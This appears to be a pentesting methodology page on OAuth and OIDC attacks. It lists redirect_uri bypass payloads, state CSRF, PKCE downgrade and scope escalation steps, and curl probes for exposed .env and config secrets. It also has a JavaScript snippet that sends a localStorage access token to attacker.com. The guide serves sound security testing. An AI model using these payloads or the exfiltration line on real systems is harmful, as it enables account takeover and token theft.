# OAuth and OIDC Attacks

> **OWASP Mapping:** WSTG-ATHN-01 — Testing for Credentials Transported over an Encrypted Channel
> **OWASP Top 10:** A07:2021 — Identification and Authentication Failures
> **CWE:** CWE-287
> **Detection Risk:** Low
> **Impact Risk:** Critical

---

## Strategic Overview

OAuth 2.0 and OpenID Connect (OIDC) are the dominant standards for delegated authorization and federated authentication on the modern web. Their security depends on precise implementation of complex multi-party flows involving redirects, tokens, and cryptographic validation. The attack surface is substantial because each flow involves multiple request-response exchanges between the client application, authorization server, and resource server, and a flaw at any point can compromise the entire chain.

Detection risk is low because OAuth attacks exploit legitimate protocol features -- redirect URIs, token exchanges, and scope requests are all normal operations. Distinguishing a malicious redirect_uri manipulation from a legitimate authorization flow requires deep inspection that most monitoring systems do not perform.

---

## Technical Deep-Dive

### OAuth 2.0 Flow Overview

Understanding the grant types is essential for identifying attack surfaces:

**Authorization Code Flow (Most Secure for Server-Side Apps):**
```
1. Client redirects user to authorization server with client_id, redirect_uri, scope, state
2. User authenticates and authorizes
3. Authorization server redirects to redirect_uri with authorization code
4. Client exchanges code + client_secret for access token (server-to-server)
5. Client uses access token to access resources
```

**Implicit Flow (Deprecated, Still Found in Legacy Apps):**
```
1. Client redirects user to authorization server
2. User authenticates and authorizes
3. Authorization server redirects with access token in URL fragment
4. Client-side JavaScript extracts token from fragment
Attack surface: token exposed in browser history, Referer headers, XSS
```

**Client Credentials Flow (Machine-to-Machine):**
```
1. Client sends client_id and client_secret directly to token endpoint
2. Authorization server returns access token
Attack surface: client secret exposure
```

**Device Code Flow:**
```
1. Client displays a code and URL to user
2. User enters code on a separate device
3. Client polls authorization server until user completes authorization
Attack surface: social engineering user to enter attacker's code
```

### Authorization Code Theft via Open Redirect

If the application has an open redirect vulnerability on any page within the same domain, it can be chained with OAuth to steal authorization codes:

```
Legitimate flow:
https://auth.target.com/authorize?
  response_type=code&
  client_id=app123&
  redirect_uri=https://app.target.com/callback&
  state=random123

Attack flow (if redirect_uri validation is loose):
https://auth.target.com/authorize?
  response_type=code&
  client_id=app123&
  redirect_uri=https://app.target.com/redirect?url=https://attacker.com&
  state=random123
```

The authorization code is appended to the redirect URL. If the redirect chains to an attacker-controlled domain, the code is captured.

### redirect_uri Manipulation and Validation Bypass

The redirect_uri is the critical trust anchor in OAuth. Bypassing its validation is the highest-value OAuth attack.

**Common Bypass Techniques:**

```
Registered URI: https://app.target.com/callback

# Subdirectory traversal
redirect_uri=https://app.target.com/callback/../other-page

# Parameter addition
redirect_uri=https://app.target.com/callback?next=https://attacker.com

# Fragment injection
redirect_uri=https://app.target.com/callback#@attacker.com

# Subdomain variation
redirect_uri=https://evil.app.target.com/callback

# URL encoding tricks
redirect_uri=https://app.target.com%2f%2fattacker.com/callback

# Localhost/IP variations (development oversight)
redirect_uri=http://localhost:8080/callback
redirect_uri=http://127.0.0.1/callback

# Case sensitivity
redirect_uri=https://APP.TARGET.COM/callback

# Path traversal with dot segments
redirect_uri=https://app.target.com/callback/..%2f..%2f
```

**Testing Methodology in Burp:**

1. Intercept the authorization request in Proxy
2. Send to Repeater
3. Systematically modify `redirect_uri` with each bypass technique
4. Observe the response -- 302 redirect indicates accepted URI; error response indicates rejected
5. For accepted URIs, verify the code is actually appended to the redirect

### State Parameter CSRF Attacks

The `state` parameter prevents CSRF in OAuth flows. When missing or improperly validated:

**Attack: Forcing Account Linking**

```
1. Attacker initiates OAuth flow with their own account
2. Attacker captures the callback URL with authorization code:
   https://app.target.com/callback?code=ATTACKER_CODE&state=xxx
3. Attacker drops the request (does not complete the flow)
4. Attacker sends this URL to the victim (e.g., via CSRF page)
5. Victim's browser completes the OAuth flow
6. Victim's account is now linked to attacker's OAuth identity
7. Attacker can log in as victim via OAuth
```

**Testing:**
- Remove the `state` parameter entirely and check if the flow completes
- Use a `state` value from a different session
- Submit the callback URL in a different browser session
- Check if `state` is validated on the callback endpoint

### PKCE Downgrade Attacks

PKCE (Proof Key for Code Exchange) protects against authorization code interception, particularly for public clients. If the server does not mandate PKCE:

```
Normal PKCE flow:
1. Client generates code_verifier (random string)
2. Client computes code_challenge = SHA256(code_verifier)
3. Authorization request includes code_challenge
4. Token exchange includes code_verifier
5. Server verifies SHA256(code_verifier) == stored code_challenge

Downgrade attack:
1. Attacker intercepts authorization code
2. Attacker sends token exchange request WITHOUT code_verifier
3. If server accepts the exchange without PKCE validation, token is issued
```

**Testing:**
- Initiate OAuth flow with PKCE parameters
- On the token exchange step, omit `code_verifier`
- If the server issues a token, PKCE is not enforced
- Also test `code_challenge_method=plain` (code_verifier sent as-is, defeating the purpose)

### Token Leakage via Referer Header

When tokens appear in URLs (common in implicit flow), they leak through Referer headers:

```
1. Implicit flow redirects to:
   https://app.target.com/callback#access_token=SECRET_TOKEN

2. If the callback page loads external resources:
   <script src="https://cdn.analytics.com/track.js"></script>
   <img src="https://tracking.thirdparty.com/pixel.gif">

3. The Referer header sent to these external resources contains the full URL
   including the fragment (in some browsers/contexts)
```

**Testing:**
- Inspect the callback page for external resource loads
- Check `Referrer-Policy` headers
- Monitor Burp Proxy for outgoing requests with tokens in Referer
- Note: URL fragments are not sent in Referer by specification, but some implementations move tokens to query parameters

### Scope Manipulation and Privilege Escalation

OAuth scopes define what access a token grants. Manipulating scope requests can escalate privileges:

```http
# Normal scope request
GET /authorize?scope=read:profile

# Escalated scope request
GET /authorize?scope=read:profile write:profile admin
GET /authorize?scope=read:profile%20admin
GET /authorize?scope=*
```

**Testing:**
- Add additional scopes to the authorization request
- Check if the consent screen reflects the additional scopes
- If no consent screen is shown (pre-authorized app), escalated scopes may be silently granted
- Test if the token endpoint returns a token with broader scope than requested
- Inspect the token (if JWT) for granted scopes vs requested scopes

### Client Secret Exposure

**Common exposure locations:**
- JavaScript source code (SPA applications)
- Mobile application binaries (decompilable)
- Public git repositories (history search)
- Client-side configuration files
- Error messages that reflect configuration
- `.env` files accessible via path traversal

```bash
# Search for exposed secrets in JavaScript
curl -s https://app.target.com/main.js | grep -i "client_secret\|clientSecret\|api_key"

# Check common config endpoints
curl -s https://app.target.com/.env
curl -s https://app.target.com/config.json
curl -s https://app.target.com/api/config
```

With a client secret, an attacker can exchange stolen authorization codes for tokens or impersonate the application.

### Token Theft via XSS

If the application is vulnerable to XSS and stores OAuth tokens in accessible locations:

```javascript
// Token in localStorage
var token = localStorage.getItem('access_token');
fetch('https://attacker.com/steal?token=' + token);

// Token in sessionStorage
var token = sessionStorage.getItem('oauth_token');

// Token in JavaScript variable
// Search page source for token patterns

// Token in cookie (if not HttpOnly)
document.cookie; // Contains access_token=xxx
```

### OIDC-Specific Attacks

**ID Token Validation Bypass:**

OIDC extends OAuth with ID tokens (JWTs containing user identity). Weak validation allows:

```
1. Modify the `sub` (subject) claim to impersonate another user
2. Change the `aud` (audience) claim to use a token across applications
3. Alter the `iss` (issuer) claim to accept tokens from attacker-controlled IdP
4. Manipulate `exp` to extend token lifetime
```

See [JWT Attacks](jwt-attacks.md) for detailed JWT manipulation techniques.

**Nonce Reuse:**

The OIDC `nonce` parameter binds an ID token to a session, preventing replay:

```
1. Capture a valid authorization response with ID token
2. Replay the entire response in a new session
3. If the application does not validate the nonce against the session, replay succeeds
```

**Testing:**
- Remove the `nonce` parameter from the authorization request
- Reuse a nonce from a previous request
- Submit an ID token with a valid nonce from a different session

### Burp Suite OAuth Testing Workflow

1. **Map the OAuth flow:** Use Proxy to capture the complete authorization flow, identifying all endpoints, parameters, and tokens
2. **Test redirect_uri:** Send the authorization request to Repeater and systematically test bypass techniques
3. **Analyze tokens:** Send tokens to Decoder for Base64/JWT decoding; use Sequencer for entropy analysis
4. **Test state validation:** Replay callback URLs in different sessions
5. **Scope testing:** Modify scope parameters in Repeater
6. **Token storage inspection:** Search HTTP history for tokens in URLs, headers, and bodies

---

## Detection & Mitigation Awareness

Defenders monitor for:
- Authorization requests with unusual redirect_uri values
- Token exchange requests without PKCE code_verifier
- Multiple authorization codes generated for the same client in rapid succession
- Tokens used from unexpected IP addresses or geographic locations
- Scope escalation patterns in authorization logs

**Testing considerations:**
- OAuth testing requires at least two user accounts to test cross-user attacks
- Some attacks require a registered OAuth client (request test client from application owner)
- Document all grant types supported by the application
- Test each flow independently for vulnerabilities

---

## Cross-References

- [JWT Attacks](jwt-attacks.md) -- JWT manipulation for OAuth/OIDC tokens
- [SAML Attacks](saml-attacks.md) -- Alternative federated authentication protocol
- [SSO Attacks](sso-attacks.md) -- SSO-level OAuth/OIDC weaknesses
- [SPA Security](../09-api-and-modern-stack/spa-security.md) -- OAuth in single-page applications
- [Session Management](session-management.md) -- Session handling around OAuth flows

---

## References

- OWASP Testing Guide: WSTG-ATHN-01
- RFC 6749: The OAuth 2.0 Authorization Framework
- RFC 7636: Proof Key for Code Exchange (PKCE)
- OpenID Connect Core 1.0 Specification
- PortSwigger Web Security Academy: OAuth Authentication Vulnerabilities
- OAuth 2.0 Security Best Current Practice (RFC 6819)
- Phillipe De Ryck: OAuth 2.0 Security Pitfalls
